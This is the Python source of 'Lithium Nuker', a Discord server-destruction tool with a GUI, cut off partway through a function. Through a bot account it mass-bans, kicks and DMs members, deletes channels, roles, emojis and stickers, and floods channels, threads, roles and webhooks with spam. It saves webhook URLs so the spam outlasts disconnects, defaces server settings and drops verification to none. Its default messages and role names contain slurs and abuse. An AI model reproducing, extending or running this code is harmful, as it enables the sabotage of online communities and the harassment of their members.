#!/usr/bin/env python3
"""
Please DO NOT SKID OR TAKE CREDIT FOR THIS CODE THIS CODE WAS MADE BY MP40/DJ & FULISM
"""
import sys
import asyncio
import threading
import random
import traceback
import os
import json
import time
import base64
import string
from dataclasses import dataclass, field
from typing import Set, Optional, List, Dict, Any
from datetime import datetime, timezone, timedelta
import tkinter as tk
from tkinter import ttk, messagebox, simpledialog
try:
    import discord
    from discord.ext import commands
except ImportError:
    try:
        root = tk.Tk()
        root.withdraw()
        messagebox.showerror(
            "Missing Dependencies",
            "discord.py is not installed.\n\n"
            "Run: pip install discord.py\n\n"
            "Or use the included Install_Dependencies.bat"
        )
        root.destroy()
    except Exception:
        print("ERROR: discord.py not installed. Run: pip install discord.py")
    sys.exit(1)
try:
    import aiohttp
except ImportError:
    pass

APP_TITLE = "Lithium Nuker | Enhanced Ultimate Edition v2.0 | Engineered by Doug Jones"
APP_WIDTH = 1200
APP_HEIGHT = 950
APP_MIN_WIDTH = 1000
APP_MIN_HEIGHT = 750
PURPLE = "#A020F0"
PURPLE_BRIGHT = "#C040FF"
BG_DARK = "#0d0d0d"
BG_LOG = "#0a0a0a"
TEXT_WHITE = "#ffffff"
TEXT_GRAY = "#b0b0b0"
TEXT_RED = "#ff4444"
TEXT_GREEN = "#00ff88"
TEXT_YELLOW = "#ffff44"
TEXT_CYAN = "#00ffff"
TEXT_ORANGE = "#ff8800"
HOVER_PURPLE = "#C040FF"
PRESS_PURPLE = "#8000CC"
BUTTON_DISABLED_BG = "#333333"
DEFAULT_DM_MESSAGE = "GET FUCKING NUKED BY LITHIUM HACKS PUSSY"
BRAND_NAME = "Lithium Hacks On Top"
ROLE_NAMES = [
    "Get Hacked by MP40 N FULISM",
    "Faggot!",
    "Skid-ass-Bitch!",
    "Lithium Tools On TOP!",
    "Get Nuked By DJ",
    "Download Lithium Tools",
    "LITHIUM OWNS YOU",
    "Doug Jones Was Here",
    "NUKED-LOL",
    "CRY-MORE-PLS",
    "RAT-PACK-ON-TOP",
    "SERVER-DEAD-LMAO"
]
CHANNEL_NAMES = [BRAND_NAME]
WEBHOOK_NAMES = [
    "Lithium Nuker",
    "Doug Jones",
    "Nuke Bot",
    "Server Killer",
    "GET NUKED"
]
NICKNAME_POOL = [
    "NUKED BY LITHIUM",
    "GET FUCKED",
    "DOUG JONES OWNED",
    "LITHIUM VICTIM",
    "RIP BOZO",
    "CRY MORE",
    "L + RATIO + NUKED",
    "SKIDDED ON",
    "LITHIUM TOOLS OP"
]
DEFAULT_EMBED_JSON = {
    "title": "LITHIUM HACKS — SERVER ANNIHILATED",
    "description": "This server has been completely compromised by Doug Jones.\nLithium Tools — We Own The Network.",
    "color": 10485760,
    "footer": {"text": "Lithium Nuker Ultimate | Engineered by Doug Jones"},
    "timestamp": ""
}
BANNER = r"""
████      ███ █████████ ███   ███ ███ ███   ███ ███▄▄ ▄▄███         ▄██████▄  ███████▄       
████      ███    ███    ███   ███ ███ ███   ███ ███▀███▀███        ███▀  ▀███ ███   ███     
████      ███    ███    ███▀▀▀███ ███ ███   ███ ███     ███        ███    ███ ███████▀      
████▄▄▄▄▄ ███    ███    ███   ███ ███ ███▄▄▄███ ███     ███  IS    ▀███▄▄███▀ ███         
▀▀▀▀▀▀▀▀▀ ▀▀▀    ▀▀▀    ▀▀▀   ▀▀▀ ▀▀▀  ▀▀▀▀▀▀▀  ▀▀▀     ▀▀▀          ▀▀▀▀▀▀   ▀▀▀            
                                                                           
      
         — 34 NUKE VECTORS UNLOCKED — Made by MP40 & Fulism
"""
PERSISTENCE_FILE = "lithium_persistent_webhooks.json"
PERSISTENT_WEBHOOKS: set = set()

def _load_persistent_webhooks():
    """Load webhook URLs from disk so spam survives process restart."""
    global PERSISTENT_WEBHOOKS
    try:
        if os.path.exists(PERSISTENCE_FILE):
            with open(PERSISTENCE_FILE, 'r') as f:
                data = json.load(f)
                PERSISTENT_WEBHOOKS = set(data.get('urls', []))
    except Exception:
        PERSISTENT_WEBHOOKS = set()

def _save_persistent_webhooks():
    """Persist webhook URLs to disk for spam survival across reconnects."""
    try:
        with open(PERSISTENCE_FILE, 'w') as f:
            json.dump({'urls': list(PERSISTENT_WEBHOOKS)}, f)
    except Exception:
        pass

def _add_persistent_webhook(url: str):
    PERSISTENT_WEBHOOKS.add(url)
    _save_persistent_webhooks()

def _clear_persistent_webhooks():
    global PERSISTENT_WEBHOOKS
    PERSISTENT_WEBHOOKS = set()
    try:
        if os.path.exists(PERSISTENCE_FILE):
            os.remove(PERSISTENCE_FILE)
    except Exception:
        pass

_load_persistent_webhooks()

@dataclass
class OperationState:
    is_authenticated: bool = False
    target_guild: Optional['discord.Guild'] = None
    running_commands: Set[str] = field(default_factory=set)
    stop_event: Optional[asyncio.Event] = None
    total_members: int = 0
    processed_count: int = 0
    total_operations: int = 0
    completed_operations: int = 0
    spam_tasks: List[asyncio.Task] = field(default_factory=list)
    nuke_all_active: bool = False

class RateLimitHandler:
    @staticmethod
    async def execute_with_backoff(coro, max_retries=5):
        for attempt in range(max_retries):
            try:
                return await coro
            except discord.HTTPException as e:
                if e.status == 429:
                    retry_after = getattr(e, 'retry_after', None) or (2 ** attempt * 0.5)
                    await asyncio.sleep(min(retry_after, 30))
                else:
                    raise
        raise RuntimeError(f"Max retries ({max_retries}) exceeded for rate-limited operation.")

class AsyncBridge:
    def __init__(self):
        self.loop = None
        self.thread = None
    def start(self):
        self.loop = asyncio.new_event_loop()
        self.thread = threading.Thread(target=self._run_loop, daemon=True)
        self.thread.start()
    def _run_loop(self):
        asyncio.set_event_loop(self.loop)
        self.loop.run_forever()
    def schedule(self, coro):
        if not self.loop:
            return None
        return asyncio.run_coroutine_threadsafe(coro, self.loop)
    def run_sync(self, coro, timeout=30):
        if not self.loop:
            return None
        future = asyncio.run_coroutine_threadsafe(coro, self.loop)
        return future.result(timeout=timeout)
    def shutdown(self):
        if self.loop:
            self.loop.call_soon_threadsafe(self.loop.stop)
        if self.thread and self.thread.is_alive():
            self.thread.join(timeout=3)

class HackerGlitch:
    def __init__(self, parent):
        self.parent = parent
        self.canvas = tk.Canvas(
            parent, bg=BG_DARK, highlightthickness=0, borderwidth=0
        )
        self.canvas.place(x=0, y=0, relwidth=1.0, relheight=1.0)
        self.canvas.lower()
        self.glitch_bars = []
        self.scanline_offset = 0
        self.fragments = []
        self.frame_count = 0
        self.running = True
        self._after_id = None
        self.hex_chars = "0123456789ABCDEF"
        self.glitch_colors = [
            PURPLE, PURPLE_BRIGHT, TEXT_CYAN, "#ff00ff",
            "#00ff88", "#ff4444", "#00ccff", "#9900ff"
        ]
        self._after_id = self.parent.after(200, self._animate)
    def _get_size(self):
        try:
            self.parent.update_idletasks()
        except Exception:
            pass
        w = self.parent.winfo_width()
        h = self.parent.winfo_height()
        if w < 10:
            w = APP_WIDTH
        if h < 10:
            h = APP_HEIGHT
        return w, h
    def _animate(self):
        if not self.running:
            return
        try:
            self.frame_count += 1
            self.canvas.delete("glitch")
            w, h = self._get_size()
            self.scanline_offset = (self.scanline_offset + 2) % 6
            for y in range(self.scanline_offset, h, 6):
                self.canvas.create_line(
                    0, y, w, y, fill="#ffffff",
                    width=1, stipple="gray25", tags="glitch"
                )
            if self.frame_count % random.randint(3, 8) == 0:
                bar_y = random.randint(0, max(1, h - 30))
                bar_h = random.randint(4, 25)
                bar_w = random.randint(60, w)
                bar_x = random.randint(-20, max(1, w - bar_w))
                color = random.choice(self.glitch_colors)
                offset_x = random.choice([0, 0, 0, 0, random.randint(-40, 40)])
                self.glitch_bars.append({
                    "x": bar_x + offset_x, "y": bar_y,
                    "w": bar_w, "h": bar_h,
                    "color": color, "life": random.randint(2, 6)
                })
            surviving = []
            for bar in self.glitch_bars:
                bar["life"] -= 1
                if bar["life"] <= 0:
                    continue
                c = "#ffffff" if bar["life"] == 1 else bar["color"]
                self.canvas.create_rectangle(
                    bar["x"], bar["y"],
                    bar["x"] + bar["w"], bar["y"] + bar["h"],
                    fill=c, outline="", tags="glitch"
                )
                surviving.append(bar)
            self.glitch_bars = surviving
            if self.frame_count % random.randint(4, 12) == 0:
                frag_x = random.randint(10, max(11, w - 120))
                frag_y = random.randint(10, max(11, h - 40))
                frag_text = ''.join(random.choice(self.hex_chars) for _ in range(random.randint(4, 12)))
                self.fragments.append({
                    "x": frag_x, "y": frag_y,
                    "text": frag_text,
                    "color": random.choice(self.glitch_colors),
                    "life": random.randint(3, 10)
                })
            frag_surv = []
            for frag in self.fragments:
                frag["life"] -= 1
                if frag["life"] <= 0:
                    continue
                self.canvas.create_text(
                    frag["x"], frag["y"],
                    text=frag["text"],
                    fill=frag["color"],
                    font=("Consolas", random.randint(7, 11)),
                    anchor="nw", tags="glitch"
                )
                frag_surv.append(frag)
            self.fragments = frag_surv
            if random.random() < 0.02:
                self.canvas.create_rectangle(
                    0, 0, w, h,
                    fill="#ffffff", stipple="gray75", tags="glitch"
                )
        except Exception:
            pass
        self._after_id = self.parent.after(50, self._animate)
    def stop(self):
        self.running = False
        if self._after_id:
            try:
                self.parent.after_cancel(self._after_id)
            except Exception:
                pass

class NukerBot(commands.Bot):
    def __init__(self, on_ready_cb, on_disconnect_cb, token=None):
        intents = discord.Intents.default()
        intents.members = True
        intents.message_content = True
        intents.guilds = True
        intents.moderation = True
        super().__init__(command_prefix="!", intents=intents)
        self._on_ready_cb = on_ready_cb
        self._on_disconnect_cb = on_disconnect_cb
        self._token = token
        self._nuke_all_guild_id = None
        self._should_reconnect = True

    async def on_ready(self):
        print(f"[BOT] Logged in as {self.user}")
        if self._on_ready_cb:
            self._on_ready_cb(self)
        if self._nuke_all_guild_id:
            await asyncio.sleep(2)
            guild = self.get_guild(self._nuke_all_guild_id)
            if guild:
                print(f"[BOT] Auto-resuming NUKE ALL on {guild.name}")
    async def on_disconnect(self):
        if self._on_disconnect_cb:
            self._on_disconnect_cb()
        if self._nuke_all_guild_id and self._should_reconnect:
            print("[BOT] Disconnect detected during NUKE ALL. Reconnecting...")
            await asyncio.sleep(3)

    async def close(self):
        self._should_reconnect = False
        await super().close()

class CommandExecutor:
    def __init__(self, log_callback, state, progress_callback=None):
        self.log = log_callback
        self.state = state
        self.progress = progress_callback
        self.rate_handler = RateLimitHandler()
        self.webhook_cache: List[discord.Webhook] = []
        self.spam_active = False
        self._persistent_webhook_task = None
        self._nuke_all_task = None

    async def _check_role_hierarchy(self, member):
        return member.guild.me.top_role > member.top_role
    def _stopped(self):
        if self.state.nuke_all_active:
            return False
        return self.state.stop_event and self.state.stop_event.is_set()

    async def _spawn_persistent_webhook_spam(self):
        """Fire-and-forget webhook spam using aiohttp that survives bot disconnect."""
        if 'aiohttp' not in sys.modules:
            return
        if self._persistent_webhook_task and not self._persistent_webhook_task.done():
            return

        async def _spam_loop():
            session = aiohttp.ClientSession()
            spam_count = 0
            while True:
                if not PERSISTENT_WEBHOOKS:
                    await asyncio.sleep(1)
                    continue
                for url in list(PERSISTENT_WEBHOOKS):
                    payload = {
                        "content": f"**LITHIUM NUKER — UNSTOPPABLE WEBHOOK SPAM** — {random.randint(100000,999999)} — @everyone GET NUKED BY DOUG JONES",
                        "username": random.choice(WEBHOOK_NAMES),
                    }
                    try:
                        async with session.post(url, json=payload, timeout=aiohttp.ClientTimeout(total=5)) as resp:
                            if resp.status in (404, 401):
                                PERSISTENT_WEBHOOKS.discard(url)
                                _save_persistent_webhooks()
                            elif resp.status == 204:
                                spam_count += 1
                                if spam_count % 50 == 0:
                                    self.log(f"[Persistent Webhook Spam] {spam_count} messages delivered", "nuke")
                    except Exception:
                        pass
                    await asyncio.sleep(0.3)
                await asyncio.sleep(0.1)

        self._persistent_webhook_task = asyncio.create_task(_spam_loop())

    async def _extract_and_persist_webhooks(self, guild):
        """Extract all webhook URLs from channels and persist them."""
        try:
            for ch in guild.text_channels:
                try:
                    webhooks = await ch.webhooks()
                    for wh in webhooks:
                        if wh.url:
                            _add_persistent_webhook(wh.url)
                except Exception:
                    pass
        except Exception:
            pass

    async def mass_dm(self, guild, message):
        cmd = "mass_dm"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        self.state.total_members = len(members)
        self.state.processed_count = 0
        success = failed = 0
        self.log(f"[Mass DM] Starting. Target: {len(members)} members.")
        sem = asyncio.Semaphore(3)
        async def dm_one(member):
            nonlocal success, failed
            if self._stopped():
                return
            async with sem:
                try:
                    await self.rate_handler.execute_with_backoff(member.send(message))
                    success += 1
                except discord.Forbidden:
                    failed += 1
                except Exception as e:
                    failed += 1
                    self.log(f"[Mass DM] Error {member}: {e}", "error")
                finally:
                    self.state.processed_count += 1
                    if self.state.processed_count % 10 == 0:
                        self.log(f"[Mass DM] {self.state.processed_count}/{self.state.total_members}", "info")
                        if self.progress:
                            self.progress(cmd, self.state.processed_count, self.state.total_members)
                await asyncio.sleep(1.0 + random.uniform(0.2, 0.8))
        await asyncio.gather(*[dm_one(m) for m in members])
        self.log(f"[Mass DM] Done. {success} sent, {failed} failed.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_kick(self, guild):
        cmd = "mass_kick"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        kicked = 0
        self.log(f"[Mass Kick] Starting. Target: {len(members)}.")
        for m in members:
            if self._stopped():
                break
            if not await self._check_role_hierarchy(m):
                continue
            try:
                await self.rate_handler.execute_with_backoff(m.kick(reason="Lithium Nuker — Doug Jones"))
                kicked += 1
                self.log(f"[Mass Kick] Kicked {m} ({kicked})", "info")
            except Exception as e:
                self.log(f"[Mass Kick] Failed {m}: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Kick] Done. {kicked} kicked.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_ban(self, guild):
        cmd = "mass_ban"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        banned = 0
        self.log(f"[Mass Ban] Starting. Target: {len(members)}.")
        for m in members:
            if self._stopped():
                break
            if not await self._check_role_hierarchy(m):
                continue
            try:
                await self.rate_handler.execute_with_backoff(m.ban(reason="Lithium Nuker — Doug Jones"))
                banned += 1
                self.log(f"[Mass Ban] Banned {m} ({banned})", "info")
            except Exception as e:
                self.log(f"[Mass Ban] Failed {m}: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Ban] Done. {banned} banned.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_channels(self, guild):
        cmd = "spam_channels"
        self.state.running_commands.add(cmd)
        idx = 1
        self.log("[Spam Channels] Creating text channels...")
        while not self._stopped():
            try:
                await self.rate_handler.execute_with_backoff(
                    guild.create_text_channel(f"{BRAND_NAME}-{idx}")
                )
                if idx % 5 == 0:
                    self.log(f"[Spam Channels] Created {idx} channels.", "info")
                idx += 1
            except discord.Forbidden:
                self.log("[Spam Channels] Forbidden, stopping.", "error")
                break
            except Exception as e:
                self.log(f"[Spam Channels] Error: {e}", "error")
                await asyncio.sleep(1.0)
            await asyncio.sleep(0.3)
        self.log(f"[Spam Channels] Done. {idx - 1} created.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_voice_channels(self, guild):
        cmd = "spam_voice"
        self.state.running_commands.add(cmd)
        idx = 1
        self.log("[Spam Voice] Creating voice channels...")
        while not self._stopped():
            try:
                await self.rate_handler.execute_with_backoff(
                    guild.create_voice_channel(f"{BRAND_NAME}-vc-{idx}")
                )
                if idx % 5 == 0:
                    self.log(f"[Spam Voice] Created {idx} voice channels.", "info")
                idx += 1
            except discord.Forbidden:
                self.log("[Spam Voice] Forbidden, stopping.", "error")
                break
            except Exception as e:
                self.log(f"[Spam Voice] Error: {e}", "error")
                await asyncio.sleep(1.0)
            await asyncio.sleep(0.3)
        self.log(f"[Spam Voice] Done. {idx - 1} created.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_threads(self, guild):
        cmd = "spam_threads"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        if not channels:
            self.log("[Spam Threads] No text channels found.", "error")
            self.state.running_commands.discard(cmd)
            return
        created = 0
        self.log(f"[Spam Threads] Creating threads across {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            for _ in range(5):
                if self._stopped():
                    break
                try:
                    msg = await self.rate_handler.execute_with_backoff(
                        ch.send(f"**THREAD BOMB** — Lithium Nuker — {random.randint(1000,9999)}")
                    )
                    await self.rate_handler.execute_with_backoff(
                        msg.create_thread(name=f"{BRAND_NAME}-thread", auto_archive_duration=1440)
                    )
                    created += 1
                    if created % 10 == 0:
                        self.log(f"[Spam Threads] Created {created} threads.", "info")
                except Exception as e:
                    self.log(f"[Spam Threads] Error: {e}", "error")
                await asyncio.sleep(0.5)
        self.log(f"[Spam Threads] Done. {created} threads created.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_roles(self, guild):
        cmd = "spam_roles"
        self.state.running_commands.add(cmd)
        created = 0
        idx = 0
        self.log("[Spam Roles] Creating roles...")
        while not self._stopped():
            name = ROLE_NAMES[idx % len(ROLE_NAMES)]
            try:
                await self.rate_handler.execute_with_backoff(
                    guild.create_role(
                        name=name,
                        color=discord.Color(random.randint(0, 0xFFFFFF)),
                        permissions=discord.Permissions.none(),
                        hoist=False,
                        mentionable=False,
                        reason="Lithium Nuker"
                    )
                )
                created += 1
                idx += 1
                if created % 10 == 0:
                    self.log(f"[Spam Roles] Created {created}.", "info")
            except discord.Forbidden:
                self.log("[Spam Roles] Forbidden, stopping.", "error")
                break
            except Exception as e:
                self.log(f"[Spam Roles] Error: {e}", "error")
                await asyncio.sleep(0.5)
            await asyncio.sleep(0.3)
        self.log(f"[Spam Roles] Done. {created} created.", "success")
        self.state.running_commands.discard(cmd)

    async def delete_channels(self, guild):
        cmd = "delete_channels"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels) + list(guild.voice_channels) + list(guild.categories)
        for attr in ('forums', 'stage_channels'):
            try:
                channels.extend(getattr(guild, attr, []))
            except Exception:
                pass
        deleted = 0
        self.log(f"[Delete Channels] Purging {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                await self.rate_handler.execute_with_backoff(ch.delete(reason="Lithium Nuker"))
                deleted += 1
                self.log(f"[Delete Channels] Deleted #{ch.name} ({deleted})", "info")
            except Exception as e:
                self.log(f"[Delete Channels] Failed #{ch.name}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Delete Channels] Done. {deleted} deleted.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_embeds(self, guild):
        cmd = "spam_embeds"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        self.log(f"[Spam Embeds] Starting in {len(channels)} channels.")
        while not self._stopped():
            for ch in channels:
                if self._stopped():
                    break
                try:
                    embed = discord.Embed.from_dict({
                        **DEFAULT_EMBED_JSON,
                        "timestamp": datetime.now(timezone.utc).isoformat()
                    })
                    await self.rate_handler.execute_with_backoff(ch.send(embed=embed))
                    self.log(f"[Spam Embeds] Sent to #{ch.name}", "info")
                except Exception as e:
                    self.log(f"[Spam Embeds] Failed #{ch.name}: {e}", "error")
                await asyncio.sleep(1.0)
        self.log("[Spam Embeds] Done.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_nickname(self, guild):
        cmd = "mass_nickname"
        self.state.running_commands.add(cmd)
        members = [m for m in guild.members if not m.bot]
        changed = 0
        self.log(f"[Mass Nickname] Renaming {len(members)} members.")
        for m in members:
            if self._stopped():
                break
            if not await self._check_role_hierarchy(m):
                continue
            try:
                new_nick = random.choice(NICKNAME_POOL)
                await self.rate_handler.execute_with_backoff(
                    m.edit(nick=new_nick, reason="Lithium Nuker")
                )
                changed += 1
                if changed % 10 == 0:
                    self.log(f"[Mass Nickname] Renamed {changed} members.", "info")
            except Exception as e:
                self.log(f"[Mass Nickname] Failed {m}: {e}", "error")
            await asyncio.sleep(0.4)
        self.log(f"[Mass Nickname] Done. {changed} renamed.", "success")
        self.state.running_commands.discard(cmd)

    async def delete_roles(self, guild):
        cmd = "delete_roles"
        self.state.running_commands.add(cmd)
        roles = [r for r in guild.roles if r != guild.default_role and r < guild.me.top_role and not r.managed]
        deleted = 0
        self.log(f"[Delete Roles] Purging {len(roles)} roles.")
        for role in roles:
            if self._stopped():
                break
            try:
                await self.rate_handler.execute_with_backoff(role.delete(reason="Lithium Nuker"))
                deleted += 1
                self.log(f"[Delete Roles] Deleted @{role.name} ({deleted})", "info")
            except Exception as e:
                self.log(f"[Delete Roles] Failed @{role.name}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Delete Roles] Done. {deleted} deleted.", "success")
        self.state.running_commands.discard(cmd)

    async def delete_emojis(self, guild):
        cmd = "delete_emojis"
        self.state.running_commands.add(cmd)
        emojis = list(guild.emojis)
        deleted = 0
        self.log(f"[Delete Emojis] Purging {len(emojis)} emojis.")
        for emoji in emojis:
            if self._stopped():
                break
            try:
                await self.rate_handler.execute_with_backoff(emoji.delete(reason="Lithium Nuker"))
                deleted += 1
                self.log(f"[Delete Emojis] Deleted :{emoji.name}: ({deleted})", "info")
            except Exception as e:
                self.log(f"[Delete Emojis] Failed :{emoji.name}: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Delete Emojis] Done. {deleted} deleted.", "success")
        self.state.running_commands.discard(cmd)

    async def delete_stickers(self, guild):
        cmd = "delete_stickers"
        self.state.running_commands.add(cmd)
        stickers = list(guild.stickers)
        deleted = 0
        self.log(f"[Delete Stickers] Purging {len(stickers)} stickers.")
        for sticker in stickers:
            if self._stopped():
                break
            try:
                await self.rate_handler.execute_with_backoff(sticker.delete(reason="Lithium Nuker"))
                deleted += 1
                self.log(f"[Delete Stickers] Deleted '{sticker.name}' ({deleted})", "info")
            except Exception as e:
                self.log(f"[Delete Stickers] Failed '{sticker.name}': {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Delete Stickers] Done. {deleted} deleted.", "success")
        self.state.running_commands.discard(cmd)

    async def spam_webhooks(self, guild):
        cmd = "spam_webhooks"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        if not channels:
            self.log("[Spam Webhooks] No text channels.", "error")
            self.state.running_commands.discard(cmd)
            return
        created = 0
        self.log(f"[Spam Webhooks] Creating webhooks in {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            for _ in range(3):
                if self._stopped():
                    break
                try:
                    name = random.choice(WEBHOOK_NAMES)
                    wh = await self.rate_handler.execute_with_backoff(
                        ch.create_webhook(name=name, reason="Lithium Nuker")
                    )
                    self.webhook_cache.append(wh)
                    if wh.url:
                        _add_persistent_webhook(wh.url)
                    created += 1
                except Exception as e:
                    self.log(f"[Spam Webhooks] Error: {e}", "error")
                await asyncio.sleep(0.5)
        await self._extract_and_persist_webhooks(guild)
        try:
            asyncio.create_task(self._spawn_persistent_webhook_spam())
        except Exception:
            pass
        self.log(f"[Spam Webhooks] {created} webhooks created. Spamming...", "success")
        spam_count = 0
        while not self._stopped() and self.webhook_cache:
            for wh in self.webhook_cache[:]:
                if self._stopped():
                    break
                try:
                    await self.rate_handler.execute_with_backoff(
                        wh.send(
                            content=f"**LITHIUM NUKER WEBHOOK SPAM** — {random.randint(10000,99999)} — "
                                    f"@everyone GET NUKED BY DOUG JONES",
                            username=random.choice(WEBHOOK_NAMES),
                            avatar_url=None
                        )
                    )
                    spam_count += 1
                    if spam_count % 20 == 0:
                        self.log(f"[Spam Webhooks] {spam_count} messages sent via webhooks.", "info")
                except Exception as e:
                    self.log(f"[Spam Webhooks] Send error: {e}", "error")
                    self.webhook_cache = [x for x in self.webhook_cache if x != wh]
                await asyncio.sleep(0.5)
        self.log(f"[Spam Webhooks] Done. {spam_count} messages sent.", "success")
        self.state.running_commands.discard(cmd)

    async def rename_channels(self, guild):
        cmd = "rename_channels"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels) + list(guild.voice_channels)
        renamed = 0
        self.log(f"[Rename Channels] Renaming {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                new_name = f"{BRAND_NAME}-{random.randint(100,999)}"
                await self.rate_handler.execute_with_backoff(
                    ch.edit(name=new_name, reason="Lithium Nuker")
                )
                renamed += 1
                self.log(f"[Rename Channels] '{ch.name}' → '{new_name}' ({renamed})", "info")
            except Exception as e:
                self.log(f"[Rename Channels] Failed: {e}", "error")
            await asyncio.sleep(0.3)
        self.log(f"[Rename Channels] Done. {renamed} renamed.", "success")
        self.state.running_commands.discard(cmd)

    async def deface_server(self, guild):
        cmd = "deface_server"
        self.state.running_commands.add(cmd)
        self.log("[Deface Server] Defacing server settings...")
        try:
            new_name = f"LITHIUM-OWNED-{random.randint(1000,9999)}"
            await self.rate_handler.execute_with_backoff(
                guild.edit(name=new_name, reason="Lithium Nuker")
            )
            self.log(f"[Deface Server] Server renamed to '{new_name}'", "success")
        except Exception as e:
            self.log(f"[Deface Server] Rename failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(description="Lithium Hacks On Top — Owned by MP40 & Fulism", reason="Lithium Nuker")
            )
            self.log("[Deface Server] Description defaced.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Description failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(icon=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Icon removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Icon removal failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(banner=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Banner removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Banner removal failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(splash=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Splash removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Splash removal failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(discovery_splash=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Discovery splash removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Discovery splash failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(system_channel=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] System channel removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] System channel failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(rules_channel=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Rules channel removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Rules channel failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(public_updates_channel=None, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Public updates channel removed.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Public updates failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(afk_channel=None, afk_timeout=60, reason="Lithium Nuker")
            )
            self.log("[Deface Server] AFK settings corrupted.", "success")
        except Exception as e:
            self.log(f"[Deface Server] AFK corruption failed: {e}", "error")
        try:
            await self.rate_handler.execute_with_backoff(
                guild.edit(verification_level=discord.VerificationLevel.none, reason="Lithium Nuker")
            )
            self.log("[Deface Server] Verification level dropped to none.", "success")
        except Exception as e:
            self.log(f"[Deface Server] Verification drop failed: {e}", "error")
        if "COMMUNITY" in guild.features:
            try:
                await self.rate_handler.execute_with_backoff(
                    guild.edit(community=False, reason="Lithium Nuker")
                )
                self.log("[Deface Server] Community features disabled.", "success")
            except Exception as e:
                self.log(f"[Deface Server] Community disable failed: {e}", "error")
        if "VANITY_URL" in guild.features:
            try:
                code = f"lithium-{random.randint(1000,9999)}"
                await self.rate_handler.execute_with_backoff(
                    guild.edit(vanity_code=code, reason="Lithium Nuker")
                )
                self.log(f"[Deface Server] Vanity URL set to '{code}'", "success")
            except Exception as e:
                self.log(f"[Deface Server] Vanity URL failed: {e}", "error")
        self.log("[Deface Server] Server defacement complete.", "success")
        self.state.running_commands.discard(cmd)

    async def invite_flood(self, guild):
        cmd = "invite_flood"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        created = 0
        self.log(f"[Invite Flood] Creating invites in {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            for _ in range(3):
                if self._stopped():
                    break
                try:
                    invite = await self.rate_handler.execute_with_backoff(
                        ch.create_invite(max_age=0, max_uses=0, reason="Lithium Nuker")
                    )
                    created += 1
                    if created % 10 == 0:
                        self.log(f"[Invite Flood] {created} invites created.", "info")
                except Exception as e:
                    self.log(f"[Invite Flood] Error: {e}", "error")
                await asyncio.sleep(0.5)
        self.log(f"[Invite Flood] Done. {created} invites created.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_pin_spam(self, guild):
        cmd = "mass_pin_spam"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        pinned = 0
        self.log(f"[Mass Pin Spam] Pinning spam across {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
            try:
                msg = await self.rate_handler.execute_with_backoff(
                    ch.send(f"**LITHIUM HACKS ON TOP** — {random.randint(10000,99999)} — @everyone")
                )
                await self.rate_handler.execute_with_backoff(msg.pin(reason="Lithium Nuker"))
                pinned += 1
                if pinned % 5 == 0:
                    self.log(f"[Mass Pin Spam] {pinned} spam pins.", "info")
            except Exception as e:
                self.log(f"[Mass Pin Spam] Failed: {e}", "error")
            await asyncio.sleep(0.5)
        self.log(f"[Mass Pin Spam] Done. {pinned} spam messages pinned.", "success")
        self.state.running_commands.discard(cmd)

    async def mass_unpin(self, guild):
        cmd = "mass_unpin"
        self.state.running_commands.add(cmd)
        channels = list(guild.text_channels)
        unpinned = 0
        self.log(f"[Mass Unpin] Removing all pins from {len(channels)} channels.")
        for ch in channels:
            if self._stopped():
                break
